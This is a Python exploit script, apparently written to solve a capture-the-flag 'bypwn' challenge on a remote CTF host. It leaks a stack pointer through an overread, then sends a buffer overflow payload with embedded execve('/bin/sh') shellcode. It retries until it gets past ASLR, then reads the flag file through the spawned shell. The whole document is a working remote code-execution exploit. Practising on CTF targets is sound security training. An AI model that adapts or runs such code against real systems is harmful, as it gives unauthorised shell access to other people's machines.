#!/usr/bin/env python3
# bypwn 远程打靶 —— 宿主机直连（标准库，逐字节读）+ ASLR 重试
import socket, ssl, time, struct

host = "q53sgpsqrgvttvg5okvqfc3gdy.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997
RET_OFFSET = 0x58
shellcode = b"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05"
WHITESPACE = b" \t\n\x0b\x0c\r"

def p64(x):
    return struct.pack("<Q", x)

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)

def recv_until(s, marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

def recv_n(s, n, timeout=8):
    data = b""
    s.settimeout(timeout)
    while len(data) < n:
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

def attempt():
    s = connect()
    recv_until(s, b'well you input:\n')
    s.sendall(b'A' * 32)
    recv_until(s, b'check it, ')
    data = recv_n(s, 38)                 # 32 'A' + 6 leaked rbp bytes
    recv_until(s, b'EASY PWN PWN PWN~\n')
    leak = data[32:38]
    main_rbp = struct.unpack('<Q', leak + b'\x00\x00')[0]
    shellcode_addr = main_rbp + 0x10
    p = p64(shellcode_addr)
    if any(c in WHITESPACE for c in p[:6]):
        s.close()
        return None
    payload = b'A' * RET_OFFSET + p + shellcode
    s.sendall(payload + b'\n')
    return s

for i in range(60):
    s = attempt()
    if s is None:
        continue
    print("[+] shell achieved on attempt", i)
    time.sleep(0.3)
    s.sendall(b"cat /flag* 2>&1; echo DONE\n")
    time.sleep(1)
    out = b""
    s.settimeout(2)
    try:
        while True:
            d = s.recv(4096)
            if not d:
                break
            out += d
    except Exception:
        pass
    print("=== OUTPUT ===")
    print(out.decode(errors='replace'))
    s.close()
    break
